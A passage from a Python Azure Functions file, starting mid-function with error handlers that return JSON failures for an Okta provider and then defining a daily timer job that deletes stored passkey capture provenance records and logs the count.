        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})
    except Exception as exc:  # noqa: BLE001
        return _json_response(502, {"success": False, "provider": "okta", "error": str(exc)})


@app.function_name(name="CleanupPasskeyCaptureProvenance")
@app.timer_trigger(schedule="0 17 3 * * *", arg_name="cleanup_timer", run_on_startup=False, use_monitor=True)
def cleanup_passkey_capture_provenance_timer(cleanup_timer: func.TimerRequest) -> None:
    del cleanup_timer
    deleted = _cleanup_capture_provenance()
    logging.info("Capture provenance cleanup removed %d records.", deleted)
